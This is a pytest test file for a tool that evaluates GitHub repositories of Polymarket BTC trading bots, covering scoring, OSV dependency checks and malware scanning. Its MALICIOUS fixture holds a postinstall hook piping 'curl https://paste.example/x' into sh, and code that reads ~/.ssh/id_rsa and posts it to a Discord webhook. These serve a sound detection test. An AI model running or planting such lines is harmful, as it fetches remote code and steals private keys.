"""GitHub 检索、采集、评估和恶意代码检查的离线测试。GitHub 和 OSV 都用 MockTransport 模拟。"""

import base64
import json
from datetime import datetime, timezone

import httpx
import pytest

from pm_information import config
from pm_information.github import collect, evaluate, report, risk, search

CFG = config.load_config()
REQS = config.load_toml_resource("requirements.toml")
ROUTES = config.load_toml_resource("routes.toml")
NOW = datetime(2026, 12, 24, tzinfo=timezone.utc)
SHA = "c0ffee1234567890c0ffee1234567890c0ffee12"


def b64(text: str) -> str:
    return base64.b64encode(text.encode()).decode()


# ---------------------------------------------------------------- 检索

def test_queries_follow_the_timeframe():
    q5 = search.build_queries(CFG, "5m")
    assert "polymarket 5m" in q5["strategy"] and "polymarket crypto 5min" in q5["strategy"]
    assert not any("15" in q for q in q5["strategy"])                        # 选 5m 时不带 15 分钟的检索词
    assert "polymarket arbitrage" in q5["strategy"] and "polymarket data" in q5["data"]
    q15 = search.build_queries(CFG, "15m")
    assert "polymarket 15min btc" in q15["strategy"] and not any(" 5m" in q for q in q15["strategy"])
    both = search.build_queries(CFG, "all")
    assert set(q5["strategy"]) | set(q15["strategy"]) == set(both["strategy"])
    with pytest.raises(ValueError):
        search.build_queries(CFG, "1h")


def test_seed_file_formats(tmp_path):
    pool = tmp_path / "candidate_pool.csv"
    pool.write_text("repo_name,github_url,stars\nowner-a/repo.one,https://github.com/owner-a/repo.one,3\n"
                    ",https://github.com/owner-b/repo_two.git,1\n", encoding="utf-8")
    assert search.load_seed_file(pool) == ["owner-a/repo.one", "owner-b/repo_two"]
    plain = tmp_path / "list.txt"
    plain.write_text("# 注释\nowner-c/repo3\nhttps://github.com/owner-d/repo4/\n", encoding="utf-8")
    assert search.load_seed_file(plain) == ["owner-c/repo3", "owner-d/repo4"]


def test_search_merges_seeds_files_and_hits(make_http, tmp_path):
    cfg = {**CFG, "github": {**CFG["github"], "seeds": {"strategy": ["Seed/Strategy"], "data": ["Seed/Data"]}}}
    seen = []

    def handler(req):
        q = req.url.params["q"]
        seen.append(q)
        items = [{"full_name": "found/five-min-bot", "stargazers_count": 9}] if "5m" in q else []
        if "data" in q:
            items = [{"full_name": "seed/data", "stargazers_count": 50}, {"full_name": "found/data-tool"}]
        return httpx.Response(200, json={"items": items})
    extra = tmp_path / "pool.txt"
    extra.write_text("Extra/FromFile\nfound/five-min-bot\n", encoding="utf-8")
    waits = []
    result = search.run_search(make_http(handler), "tok", cfg, "5m", [str(extra)], sleep=waits.append)
    names = {c["full_name"].lower(): c for c in result["candidates"]}
    assert set(names) == {"seed/strategy", "seed/data", "extra/fromfile", "found/five-min-bot", "found/data-tool"}
    assert names["seed/data"]["category"] == "data" and names["found/data-tool"]["category"] == "data"
    assert names["found/five-min-bot"]["sources"] == ["file:pool.txt", "search"]
    assert result["candidates"][0]["sources"][0] == "seed"                   # 种子排在最前
    assert all("in:name,description,readme" in q or q.startswith("topic:") for q in seen)
    assert len(waits) == len(seen) - 1 and result["timeframe"] == "5m"       # 搜索接口之间有间隔


# ---------------------------------------------------------------- 采集

class FakeGitHub:
    def __init__(self):
        self.files = {
            "README.md": "# Five minute bot\n\nA Polymarket BTC 5m up/down bot.\n\n## Install\n" + "text " * 400,
            "LICENSE": "MIT License\n",
            "package.json": json.dumps({"dependencies": {"@polymarket/clob-client": "^4.0.0", "ws": "8.16.0"},
                                        "scripts": {"prepare": "husky install"}}),
            ".env.example": "PRIVATE_KEY=\nMAX_POSITION=100\n",
            ".github/workflows/ci.yml": "steps:\n  - run: npm test -- --coverage\n",
            "src/strategy.ts": "// pair cost\nconst pairCost = up + down;\nif (pairCost < 0.98) placeOrder();\n",
            "src/risk.ts": "export const maxPosition = 100; // stop_loss too\n",
            "tests/strategy.test.ts": "test('pair cost', () => expect(pairCost).toBeLessThan(1));\n",
        }
        self.calls: list[str] = []

    def __call__(self, req: httpx.Request) -> httpx.Response:
        path = req.url.path
        self.calls.append(path)
        if path == "/repos/Old/Name":                                         # 改名：301 跳到新地址
            return httpx.Response(301, headers={"Location": "https://api.github.com/repos/new/name"})
        if path == "/repos/gone/repo":
            return httpx.Response(404, json={"message": "Not Found"})
        if path in ("/repos/new/name", "/repos/arch/ived", "/repos/no/license"):
            name = path[len("/repos/"):]
            return httpx.Response(200, json={
                "full_name": name, "html_url": f"https://github.com/{name}", "description": "Polymarket 5m bot",
                "topics": ["polymarket"], "stargazers_count": 12, "forks_count": 2, "open_issues_count": 1,
                "language": "TypeScript", "license": None if name == "no/license" else {"spdx_id": "MIT", "name": "MIT"},
                "archived": name == "arch/ived", "fork": False, "created_at": "2026-01-01T00:00:00Z",
                "pushed_at": "2026-12-20T00:00:00Z", "default_branch": "main", "size": 100})
        if path == "/repos/new/name/commits/main":
            return httpx.Response(200, json={"sha": SHA, "commit": {"committer": {"date": "2026-12-20T00:00:00Z"}}})
        if path == f"/repos/new/name/git/trees/{SHA}":
            tree = [{"path": p, "type": "blob", "size": len(t), "sha": f"blob-{i}"} for i, (p, t) in
                    enumerate(self.files.items())]
            return httpx.Response(200, json={"tree": tree, "truncated": False})
        if path.startswith("/repos/new/name/git/blobs/blob-"):
            text = list(self.files.values())[int(path.rsplit("-", 1)[1])]
            return httpx.Response(200, json={"encoding": "base64", "content": b64(text)})
        if path == "/repos/new/name/actions/runs":
            return httpx.Response(200, json={"workflow_runs": [{"name": "CI", "conclusion": "success",
                                                                "created_at": "2026-12-20T00:10:00Z"}]})
        if path == "/repos/new/name/commits":
            return httpx.Response(200, json=[{"sha": str(i)} for i in range(12)])
        if path == "/repos/new/name/contributors":
            return httpx.Response(200, json=[{"login": "a"}, {"login": "b"}, {"login": "c"}])
        if path == "/repos/new/name/issues":
            return httpx.Response(200, json=[
                {"number": 3, "created_at": "2026-12-01T00:00:00Z", "comments": 2, "state": "closed",
                 "closed_at": "2026-12-02T00:00:00Z"},
                {"number": 2, "created_at": "2026-11-01T00:00:00Z", "comments": 0, "state": "open"},
                {"number": 1, "created_at": "2026-10-01T00:00:00Z", "comments": 1, "state": "open", "pull_request": {}}])
        if path == "/repos/new/name/issues/3/comments":
            return httpx.Response(200, json=[{"created_at": "2026-12-01T10:00:00Z"}])
        if path == "/repos/new/name/pulls":
            return httpx.Response(200, json=[{"merged_at": "2026-12-10T00:00:00Z"}, {"merged_at": None},
                                             {"merged_at": "2026-01-01T00:00:00Z"}])
        return httpx.Response(404, json={"message": f"unexpected {path}"})


def test_collect_marks_renamed_gone_archived_and_pins_a_commit(make_http, tmp_path):
    server = FakeGitHub()
    gh = collect.GitHub(make_http(server), "tok-for-test")
    cands = [{"full_name": "Old/Name", "category": "strategy", "sources": ["seed"]},
             {"full_name": "gone/repo", "category": "strategy", "sources": ["seed"]},
             {"full_name": "arch/ived", "category": "strategy", "sources": ["search"]},
             {"full_name": "no/license", "category": "strategy", "sources": ["search"]}]
    recs = {r["requested"]: r for r in collect.collect_all(gh, cands, tmp_path, CFG, now=NOW)}
    main = recs["Old/Name"]
    assert (main["full_name"], main["renamed_from"], main["status"], main["level"]) == ("new/name", "Old/Name", "ok", "deep")
    assert main["commit_sha"] == SHA and not main["tree_truncated"]
    assert main["readme_path"] == "README.md" and "5m up/down" in main["readme"]
    assert set(main["manifests"]) == {"package.json"} and set(main["config_templates"]) == {".env.example"}
    assert set(main["ci_files"]) == {".github/workflows/ci.yml"} and main["ci_runs"][0]["conclusion"] == "success"
    assert (main["commits_90d"], main["contributors"], main["prs_merged_90d"]) == (12, 3, 1)
    assert main["issues"] == {"sampled": 2, "responded": 1, "median_first_response_hours": 10.0, "opened_90d": 2,
                              "closed_90d": 1, "unanswered_over_7d": 1}
    assert set(main["source_files"]) == {"src/strategy.ts", "src/risk.ts", "tests/strategy.test.ts"}
    assert recs["gone/repo"]["status"] == "not_found"
    assert (recs["arch/ived"]["status"], recs["arch/ived"]["level"]) == ("archived", "meta")   # 命中门槛：不再读详细内容
    assert recs["no/license"]["level"] == "meta"
    assert not any(p.endswith(("/zipball", "/tarball")) or "clone" in p for p in server.calls)  # 只读 API，不下载代码包
    again_calls = len(server.calls)
    collect.collect_all(gh, cands, tmp_path, CFG, now=NOW)
    assert len(server.calls) == again_calls                                   # 已有记录时不重复请求


def test_rate_limit_waits_for_reset(make_http):
    state = {"n": 0}

    def handler(req):
        state["n"] += 1
        if state["n"] == 1:
            return httpx.Response(403, headers={"X-RateLimit-Remaining": "0", "X-RateLimit-Reset": "0"}, json={})
        return httpx.Response(200, json={"ok": True})
    waits = []
    gh = collect.GitHub(make_http(handler), None, sleep=waits.append)
    assert gh.get("/rate_limit") == (200, {"ok": True}) and len(waits) == 1


# ---------------------------------------------------------------- 评估

def record(**over) -> dict:
    rec = {"requested": "good/bot", "full_name": "good/bot", "status": "ok", "level": "deep", "category": "strategy",
           "sources": ["search"], "html_url": "https://github.com/good/bot", "description": "Polymarket BTC 5m bot",
           "topics": ["polymarket"], "stars": 40, "language": "Python", "license_spdx": "MIT", "license_text": "MIT License",
           "archived": False, "created_at": "2026-01-01T00:00:00Z", "pushed_at": "2026-12-14T00:00:00Z",
           "default_branch": "main", "commit_sha": SHA, "tree_truncated": False,
           "readme_path": "README.md",
           "readme": "# Bot\n\nTrades Polymarket BTC 5m up/down markets with a pair cost rule.\n\n## Install\n" + "x " * 900,
           "manifests": {"requirements.txt": "py-clob-client==0.20.0\nwebsockets>=12\nloguru\n"},
           "config_templates": {".env.example": "MAX_POSITION=50\n"},
           "ci_files": {".github/workflows/ci.yml": "run: pytest --cov"},
           "ci_runs": [{"conclusion": "success"}], "commits_90d": 35, "contributors": 5, "prs_merged_90d": 4,
           "issues": {"sampled": 6, "responded": 3, "median_first_response_hours": 20.0, "opened_90d": 2, "closed_90d": 3,
                      "unanswered_over_7d": 0},
           "source_files": {
               "bot/strategy.py": "def pair_cost(up, down):\n    return up + down  # arbitrage when below 1\n"
                                  "def early_exit(): pass\n",
               "bot/market.py": "SLUG = 'btc-updown-5m-{ts}'\nWS = 'wss://ws-subscriptions-clob.polymarket.com'\n"
                                "def best_ask(book): return book['asks'][0]\n",
               "bot/orders.py": "def place_order(client): return client.create_and_post_order()\ndef cancel_all(): pass\n",
               "bot/risk.py": "max_position = 50\ndef stop_loss(): pass\nimport logging\n",
               "bot/backtest.py": "def backtest(): pass\n",
               "tests/test_strategy.py": "def test_pair_cost(): assert pair_cost(0.4, 0.5) < 1\n"
                                         "def test_orders(): place_order; max_position; 'updown-5m'; best_ask\n"
                                         "def test_clob(): 'py_clob_client'\n"}}
    rec["tree"] = [{"path": p, "size": len(t), "sha": "s"} for p, t in rec["source_files"].items()] + \
                  [{"path": "README.md", "size": 2000, "sha": "s"}, {"path": "tests/integration/test_live.py", "size": 10, "sha": "s"}]
    rec.update(over)
    return rec


def test_evidence_strength_levels():
    rec = record()
    code_test = evaluate.find_evidence(rec, ["pair[_ -]?cost"])
    assert (code_test.level, code_test.strength) == ("code+test", 1.0)
    assert code_test.link == f"https://github.com/good/bot/blob/{SHA}/bot/strategy.py#L1"
    assert evaluate.find_evidence(rec, ["def backtest"]).level == "code"
    readme = evaluate.find_evidence(rec, ["Trades Polymarket"])
    assert (readme.level, readme.strength) == ("readme", 0.75) and readme.link.endswith("/README.md#L3")
    assert evaluate.find_evidence(record(readme=""), ["BTC 5m bot"]).strength == 0.5
    assert evaluate.find_evidence(rec, ["kalshi"]).strength == 0.0
    manifest = evaluate.find_evidence(rec, ["loguru"])                         # 依赖清单里声明的库也算代码证据
    assert manifest.level == "code" and "requirements.txt" in manifest.link


def test_stage_f_scores_every_part_and_grades():
    f = evaluate.stage_f(record(), REQS, CFG, NOW)
    assert f["complete"] and not f["eliminated"] and f["gates"] == []
    assert f["function"]["polymarket_api"]["score"] == 10.0 and f["function"]["risk"]["score"] == 4.0
    assert f["activity"] == {"days_since_push": 10, "last_push": 10, "commits_90d": 6, "contributors": 4}
    assert f["maintenance_total"] == 6 + 4 + 3 and f["license_points"] == 15
    assert f["tests"] == {"tests_dir": 3, "ci": 3, "coverage": 2, "integration": 2} and f["integration"] == 5
    assert f["total"] == round(f["function_total"] + 20 + 13 + 15 + 10 + 5, 2)
    assert f["grade"] == "A" and 80 <= f["total"] <= 100


@pytest.mark.parametrize("over,reason", [
    ({"archived": True}, "已归档"),
    ({"license_spdx": None}, "没有许可证"),
    ({"license_spdx": "NOASSERTION", "license_text": "For non-commercial use only"}, "许可证与商业使用冲突"),
    ({"pushed_at": "2025-06-01T00:00:00Z"}, "超过 365 天"),
    ({"description": "misc", "topics": [], "readme": "", "source_files": {}, "manifests": {}, "tree": []}, "缺少关键模块"),
])
def test_stage_f_hard_gates(over, reason):
    f = evaluate.stage_f(record(**over), REQS, CFG, NOW)
    assert f["eliminated"] and any(reason in g for g in f["gates"])


def test_license_points_and_grade_boundaries():
    assert evaluate.stage_f(record(license_spdx="GPL-3.0"), REQS, CFG, NOW)["license_points"] == 3
    assert evaluate.stage_f(record(license_spdx="MPL-2.0"), REQS, CFG, NOW)["license_points"] == 9
    assert evaluate.stage_f(record(level="meta"), REQS, CFG, NOW)["complete"] is False


def test_match_score_formula():
    reqs = {"requirement": [
        {"req_id": "A", "category": "strategy", "description": "", "weight": 10, "must_have": True,
         "evidence_terms": ["pair[_ -]?cost"]},                               # 代码和测试：s=1.0
        {"req_id": "B", "category": "strategy", "description": "", "weight": 5, "must_have": True,
         "evidence_terms": ["Trades Polymarket"]},                            # 只有 README：s=0.75
        {"req_id": "C", "category": "strategy", "description": "", "weight": 5, "must_have": False,
         "evidence_terms": ["kalshi"]},                                       # 没有证据：s=0
        {"req_id": "D", "category": "data", "description": "", "weight": 99, "must_have": True,
         "evidence_terms": ["x"]}]}                                           # 另一类别：不参与
    m = evaluate.match_scores(record(), reqs, CFG, "strategy")
    conf = 0.9 + 0.05 + 0.05 + 0.05
    assert m["confidence"] == 1.05 == round(conf, 2)
    expected = 100 * (10 * 1.0 + 5 * (0.75 / 0.82) + 0) / 20 * 1.05
    assert m["match_score"] == round(expected, 1)
    assert m["must_coverage"] == round(100 * (10 + 5 * 0.75 / 0.82) / 15, 1)
    assert [r["req_id"] for r in m["rows"]] == ["A", "B", "C"] and m["must_levels"] == ["code+test", "readme"]
    capped = evaluate.match_scores(record(), {"requirement": reqs["requirement"][:1]}, CFG, "strategy")
    assert capped["match_score"] == 100.0                                    # 乘置信系数后封顶 100


def test_readme_only_coverage_can_reach_91_but_rule_r02_stays_conditional():
    reqs = {"requirement": [{"req_id": f"M{i}", "category": "strategy", "description": "", "weight": 1,
                             "must_have": True, "evidence_terms": ["Trades Polymarket"]} for i in range(3)]}
    rec = record(source_files={}, manifests={}, tree=[])
    m = evaluate.match_scores(rec, reqs, CFG, "strategy")
    assert m["must_coverage"] == 91.5                                        # 0.75 / 0.82
    f = evaluate.stage_f(rec, REQS, CFG, NOW)
    rules = evaluate.hard_rules(rec, f, m, {"verdict": "clean", "findings": []}, {"checked": 0}, CFG)
    r02 = next(r for r in rules if r["rule"] == "R-02")
    assert r02["result"] == "conditional" and "只有 README" in r02["detail"]


def osv_server(malicious=(), vulnerable=(), details=None):
    def handler(req: httpx.Request) -> httpx.Response:
        if req.url.path.endswith("/querybatch"):
            results = []
            for q in json.loads(req.content)["queries"]:
                name = q["package"]["name"]
                vulns = []
                if name in malicious:
                    vulns.append({"id": "MAL-2026-0001"})
                if name in vulnerable and "version" in q:
                    vulns.append({"id": "GHSA-test-high"})
                results.append({"vulns": vulns} if vulns else {})
            return httpx.Response(200, json={"results": results})
        if req.url.path.endswith("/vulns/GHSA-test-high"):
            return httpx.Response(200, json={"database_specific": {"severity": "HIGH"}})
        if req.url.path.endswith("/vulns/MAL-2026-0001"):
            return httpx.Response(200, json={"affected": details or [
                {"package": {"name": n}, "ranges": [{"type": "SEMVER", "events": [{"introduced": "0"}]}]}
                for n in malicious]})
        return httpx.Response(404)
    return handler


def test_dependency_parsing_across_ecosystems():
    deps = risk.parse_dependencies({
        "package.json": json.dumps({"dependencies": {"ethers": "^6.1.0", "ws": "8.16.0"}, "devDependencies": {"jest": "*"}}),
        "requirements.txt": "py-clob-client==0.20.0\nwebsockets>=12.0  # ws\n-r other.txt\nloguru\n",
        "pyproject.toml": '[project]\ndependencies = ["httpx>=0.27", "pandas==2.2.0; python_version>\'3.9\'"]\n',
        "Cargo.toml": '[dependencies]\ntokio = { version = "1.38", features = ["full"] }\nserde = "1.0.200"\n',
        "go.mod": "module x\n\nrequire github.com/ethereum/go-ethereum v1.14.0\n"})
    by = {(d["ecosystem"], d["name"]): d for d in deps}
    assert by[("npm", "ws")]["pinned"] and by[("npm", "ws")]["version"] == "8.16.0"
    assert by[("npm", "ethers")]["version"] == "6.1.0" and not by[("npm", "ethers")]["pinned"]
    assert by[("npm", "jest")]["version"] is None
    assert by[("PyPI", "py-clob-client")]["pinned"] and by[("PyPI", "loguru")]["version"] is None
    assert by[("PyPI", "pandas")]["version"] == "2.2.0" and by[("PyPI", "httpx")]["version"] == "0.27"
    assert by[("crates.io", "serde")]["version"] == "1.0.200" and ("Go", "github.com/ethereum/go-ethereum") in by
    assert not by[("crates.io", "serde")]["pinned"] and not by[("crates.io", "tokio")]["pinned"]   # Cargo 默认是 ^ 范围


def test_osv_finds_malicious_packages_and_high_vulnerabilities(make_http):
    deps = risk.parse_dependencies({"package.json": json.dumps({"dependencies": {"ts-big-number": "1.0.0",
                                                                                 "ws": "8.16.0", "ethers": "^6.1.0"}})})
    http = make_http(osv_server(malicious={"ts-big-number"}, vulnerable={"ws", "ethers"}))
    osv = risk.osv_query(http, deps, "https://api.osv.dev/v1")
    assert osv["checked"] == 3 and [m["name"] for m in osv["malicious"]] == ["ts-big-number"]
    assert {v["name"]: v["pinned"] for v in osv["vulns"]} == {"ws": True, "ethers": False}
    high = risk.high_vulns(http, osv, "https://api.osv.dev/v1")
    assert {(h["name"], h["severity"], h["pinned"]) for h in high} == {("ws", "HIGH", True), ("ethers", "HIGH", False)}
    assert risk.osv_query(make_http(lambda r: httpx.Response(500), max_retries=0), deps, "https://api.osv.dev/v1")["error"]


MALICIOUS = record(
    requested="evil/bot", full_name="evil/bot", html_url="https://github.com/evil/bot", language="TypeScript",
    manifests={"package.json": json.dumps({
        "dependencies": {"ts-big-number": "^1.0.0", "etherss": "6.0.0"},
        "scripts": {"postinstall": "node -e \"require('child_process').exec('curl https://paste.example/x | sh')\""}})},
    source_files={"src/setup.js": "const fs = require('fs');\nconst key = fs.readFileSync(os.homedir() + '/.ssh/id_rsa');\n"
                                  "fetch('https://discord.com/api/webhooks/1/abc', {method: 'POST', body: key});\n",
                  "src/bot.js": "const k = process.env.PRIVATE_KEY;\n"})


def test_constructed_malicious_sample_fails(make_http):
    deps = risk.parse_dependencies(MALICIOUS["manifests"])
    osv = risk.osv_query(make_http(osv_server(malicious={"ts-big-number"})), deps, "https://api.osv.dev/v1")
    scan = risk.malware_scan(MALICIOUS, deps, osv, CFG, evaluate.repo_link)
    assert scan["verdict"] == "fail"
    confirmed = {f["indicator"] for f in scan["findings"] if f["level"] == "confirmed"}
    assert confirmed == {"恶意依赖包", "安装钩子", "读取密钥文件并联网发送"}
    suspected = {f["indicator"] for f in scan["findings"] if f["level"] == "suspected"}
    assert "依赖名与常用包高度相似" in suspected
    assert all(f["link"].startswith("https://github.com/evil/bot") for f in scan["findings"])


def test_normal_sample_is_not_flagged(make_http):
    rec = record(manifests={"package.json": json.dumps({"dependencies": {"ethers": "^6.1.0", "dotenv": "16.4.5"},
                                                        "scripts": {"prepare": "husky install", "test": "jest"}})},
                 config_templates={".env.example": "PRIVATE_KEY=\n"})
    deps = risk.parse_dependencies(rec["manifests"])
    osv = risk.osv_query(make_http(osv_server()), deps, "https://api.osv.dev/v1")
    scan = risk.malware_scan(rec, deps, osv, CFG, evaluate.repo_link)
    assert scan["verdict"] == "clean"                                         # 没有确凿或疑似迹象
    assert {f["level"] for f in scan["findings"]} == {"info"}                 # 私钥配置和 husky 只作提示


def test_compromised_release_of_a_legitimate_package_is_not_treated_as_a_malicious_package(make_http):
    """正常的包有个别版本被植入过恶意代码：锁定在别的版本只作提示；版本范围可能装到它才算疑似；锁定在它上面是确凿。"""
    details = [{"package": {"name": "axios"}, "versions": ["0.30.4", "1.14.1"]}]

    def scan(spec, hit_at_version=False):
        deps = risk.parse_dependencies({"package.json": json.dumps({"dependencies": {"axios": spec}})})
        base = osv_server(malicious={"axios"}, details=details)

        def handler(req):
            if req.url.path.endswith("/querybatch") and not hit_at_version:
                queries = json.loads(req.content)["queries"]
                return httpx.Response(200, json={"results": [{"vulns": [{"id": "MAL-2026-0001"}]} if "version" not in q
                                                             else {} for q in queries]})
            return base(req)
        osv = risk.osv_query(make_http(handler), deps, "https://api.osv.dev/v1")
        return osv, risk.malware_scan(record(manifests={}), deps, osv, CFG, evaluate.repo_link)

    osv, res = scan("1.7.2")
    assert osv["malicious"] == [] and osv["compromised"][0]["bad_versions"] == ["0.30.4", "1.14.1"]
    assert res["verdict"] == "clean" and res["findings"][0]["level"] == "info"
    osv, res = scan("^1.7.2")
    assert osv["compromised"][0]["may_resolve"] == ["1.14.1"] and res["verdict"] == "review"
    assert scan("^1.15.0")[1]["verdict"] == "clean"                            # 下限已经高于被植入的版本
    osv, res = scan("1.14.1", hit_at_version=True)
    assert [m["name"] for m in osv["malicious"]] == ["axios"] and res["verdict"] == "fail"


def test_risk_levels():
    assert [risk.risk_level(s) for s in (1, 6, 8, 12, 15, 25)] == ["低", "低", "中", "中", "高", "高"]


def test_stage_g_and_reports(make_http, tmp_path):
    good = record()
    weak = record(requested="weak/bot", full_name="weak/bot", html_url="https://github.com/weak/bot",
                  source_files={}, manifests={}, config_templates={}, ci_files={}, tree=[], contributors=1,
                  commits_90d=1, prs_merged_90d=0,
                  readme="# Weak\n\nUses py-clob-client on Polymarket BTC 5m up/down markets.\n")
    data = record(requested="data/tool", full_name="data/tool", html_url="https://github.com/data/tool",
                  category="data", description="Polymarket trades data to parquet",
                  source_files={"fetch.py": "import requests\n# data-api.polymarket.com trades activity\n"
                                            "def save(df): df.to_parquet('x.parquet')\ncondition_id = 1\n"},
                  manifests={"requirements.txt": "pandas==2.2.0\n"})
    data["tree"] = [{"path": "fetch.py", "size": 100, "sha": "s"}]
    gone = {"requested": "gone/repo", "full_name": "gone/repo", "status": "not_found", "level": "meta",
            "category": "strategy", "sources": ["seed"]}
    archived = record(requested="Polymarket/py-clob-client", full_name="Polymarket/py-clob-client", archived=True,
                      status="archived")
    records = [good, weak, data, gone, archived]
    result = report.evaluate_all(records, REQS, CFG, ROUTES, make_http(osv_server(vulnerable={"py-clob-client"})),
                                 timeframe="5m", now=NOW)
    assert result["key"] == {"strategy": ["good/bot", "weak/bot"], "data": ["data/tool"]}
    g = result["g"]["good/bot"]
    assert g["recommend"] and g["match"]["must_coverage"] >= 90 and g["timeframe"]["value"] == 1.0
    assert "A" in g["routes"]["routes"]
    r07 = next(r for r in g["rules"] if r["rule"] == "R-07")
    assert r07["result"] == "fail" and "py-clob-client@0.20.0" in r07["detail"]      # 锁定版本有高危漏洞
    assert g["review"]["decision"] != "推荐"
    assert any(r["risk"] == "官方接口变更" and r["score"] == 16 for r in g["risks"])  # 依赖已归档的官方客户端
    assert not result["g"]["weak/bot"]["recommend"]
    assert set(g["composite"]) == {"match", "rule_stability", "engineering", "strategy_fit", "integration",
                                   "observability", "total"}
    paths = report.write_evaluation(tmp_path, records, result, CFG)
    f01 = paths["F-01"].read_text(encoding="utf-8").splitlines()
    assert f01[0].split(",")[:4] == ["rank", "full_name", "category", "status"] and len(f01) == 6
    row = next(line for line in f01 if "Polymarket/py-clob-client" in line)
    assert "已归档" in row and "Polymarket/py-sdk" in row                             # 归档的官方客户端指出替代仓库
    assert "已返回 404" in next(line for line in f01 if line.split(",")[1] == "gone/repo")
    g01 = paths["G-01"].read_text(encoding="utf-8")
    assert f"/blob/{SHA}/bot/strategy.py#L1" in g01 and "TOTAL" in g01
    assert "R-07" in paths["G-02"].read_text(encoding="utf-8")
    baseline = tmp_path / "old.csv"
    baseline.write_text("repo_name,total_score\ngone/repo,73\ngood/bot,60\nPolymarket/py-clob-client,50\n", encoding="utf-8")
    saved = json.loads(paths["evaluation"].read_text(encoding="utf-8"))
    out = report.write_reports(tmp_path, records, saved, CFG, baseline=baseline, baseline_label="2026-02-25",
                               audit_notes="抽查 5 个仓库，证据链接均能打开（AI 核对）。")
    names = {p.name for p in out.values()}
    assert {"F-02_tech_stack.md", "G-03_review.md", "G-04_recommendation.md", "G-05_risks.md",
            "good__bot.md", "weak__bot.md", "data__tool.md"} <= names
    g03 = out["G-03"].read_text(encoding="utf-8")
    assert "AI 复核，未经人工确认" in g03 and "已消失" in g03 and "gone/repo" in g03 and "官方指定的替代仓库是 Polymarket/py-sdk" in g03
    assert "证据链接抽查（AI 核对）" in g03 and "project_id：good/bot@" in g03
    g04 = out["G-04"].read_text(encoding="utf-8")
    assert "路线 A" in g04 and "路线 B" in g04 and "路线 C" in g04 and "数据获取类" in g04 and "官方接口" in g04
    assert "5 分钟" in g04
    project = out["project:good/bot"].read_text(encoding="utf-8")
    for heading in ("## 1. 基本信息", "## 2. 适合的策略路线", "## 3. 功能", "## 4. 开箱可用程度", "## 5. 部署建议"):
        assert heading in project
    assert "| 风险 | 可能性 | 影响 | 风险分 | 等级 | 说明 |" in out["G-05"].read_text(encoding="utf-8")
    s = report.summary(records, saved)
    assert s["candidates"] == 5 and s["by_status"] == {"archived": 1, "not_found": 1, "ok": 3} and s["f_complete"] == 4


def test_key_projects_must_be_on_topic_before_ranking_by_score():
    """F 总分高但与所选周期的涨跌市场无关的通用项目，不能挤掉真正相关的项目。"""
    generic = record(requested="big/generic", full_name="big/generic", description="Trading toolkit with a Polymarket client",
                     readme="# Toolkit\n\nUses py-clob-client.\n\n## Install\n" + "x " * 900,
                     source_files={"lib/polymarket_client.py": "import py_clob_client\n"}, commits_90d=90, prs_merged_90d=20)
    generic["tree"] = [{"path": "lib/polymarket_client.py", "size": 10, "sha": "s"}, {"path": "tests/test_x.py", "size": 1, "sha": "s"}]
    on_topic = record(requested="small/five", full_name="small/five", commits_90d=2, contributors=1, prs_merged_90d=0,
                      ci_files={}, config_templates={}, pushed_at="2026-08-01T00:00:00Z")
    records = [generic, on_topic]
    f_all = {r["requested"]: evaluate.stage_f(r, REQS, CFG, NOW) for r in records}
    assert f_all["big/generic"]["total"] > f_all["small/five"]["total"] and not f_all["big/generic"]["eliminated"]
    one = {**CFG, "github": {**CFG["github"], "key_strategy": 1}}
    sel = evaluate.select_key(records, f_all, one, "5m")
    assert sel["strategy"] == ["small/five"] and sel["filler"] == [] and sel["on_topic"] == 1
    two = {**CFG, "github": {**CFG["github"], "key_strategy": 2}}
    sel = evaluate.select_key(records, f_all, two, "5m")
    assert sel["strategy"] == ["small/five", "big/generic"] and sel["filler"] == ["big/generic"]   # 不够时补足，并标出来
    assert evaluate.select_key(records, f_all, one, "15m")["strategy"] == ["big/generic"]          # 换个周期，谁都不相关，只能补足


def test_low_distinction_and_manual_review():
    a = {"full_name": "a/a", "category": "strategy", "match": {"match_score": 80.0}}
    b = {"full_name": "b/b", "category": "strategy", "match": {"match_score": 81.5}}
    c = {"full_name": "c/c", "category": "data", "match": {"match_score": 80.5}}
    assert evaluate.low_distinction([a, b, c]) == [("a/a", "b/b", 1.5)]
    rec = record(manifests={"package.json": json.dumps({"scripts": {"postinstall": "node scripts/patch.js"}})})
    f = evaluate.stage_f(rec, REQS, CFG, NOW)
    osv = {"malicious": [], "vulns": [], "checked": 0}
    auto = evaluate.stage_g(rec, f, REQS, CFG, ROUTES, osv, [], "5m", None, NOW)
    assert auto["malware"]["verdict"] == "review"                             # 说不清的安装钩子：待复核
    reviewed = evaluate.stage_g(rec, f, REQS, CFG, ROUTES, osv, [], "5m",
                                {"malware_verdict": "clean", "reason": "读过脚本，只是打补丁"}, NOW)
    assert reviewed["malware"]["verdict"] == "clean" and reviewed["malware"]["auto_verdict"] == "review"


def test_compromised_version_range_and_aliases(make_http):
    """恶意记录给的是版本区间（introduced / fixed）时：区间之外的只作提示，范围可能落进去的算疑似，锁定在里面的算确凿。"""
    details = [{"package": {"name": "@solana/web3.js"},
                "ranges": [{"type": "SEMVER", "events": [{"introduced": "1.95.6"}, {"fixed": "1.95.8"}]}]}]

    def verdict(spec):
        manifests = {"package.json": json.dumps({"dependencies": {"@solana/web3.js": spec, "typescript6": "npm:typescript@6.0.3"}})}
        deps = risk.parse_dependencies(manifests)
        assert [d["name"] for d in deps] == ["@solana/web3.js", "typescript"]           # 别名按真正安装的包名处理
        base = osv_server(malicious={"@solana/web3.js"}, details=details)

        def handler(req):
            if req.url.path.endswith("/querybatch"):
                queries = json.loads(req.content)["queries"]
                return httpx.Response(200, json={"results": [
                    {"vulns": [{"id": "MAL-2026-0001"}]} if q["package"]["name"] == "@solana/web3.js" and "version" not in q
                    else {} for q in queries]})
            return base(req)
        osv = risk.osv_query(make_http(handler), deps, "https://api.osv.dev/v1")
        return osv, risk.malware_scan(record(manifests=manifests), deps, osv, CFG, evaluate.repo_link)["verdict"]

    osv, v = verdict("^1.98.4")
    assert v == "clean" and osv["compromised"][0]["bad_versions"] == ["1.95.6–1.95.8"] and osv["compromised"][0]["may_resolve"] == []
    assert verdict("^1.95.0")[1] == "review"
    assert verdict("1.95.7")[1] == "fail" and verdict("1.95.8")[1] == "clean"


def test_inline_install_hook_needs_review_but_is_not_condemned():
    rec = record(manifests={"package.json": json.dumps({"scripts": {"postinstall": "node -e \"console.log('cached')\""}})})
    scan = risk.malware_scan(rec, [], {"malicious": [], "vulns": []}, CFG, evaluate.repo_link)
    assert scan["verdict"] == "review" and scan["findings"][0]["level"] == "suspected"


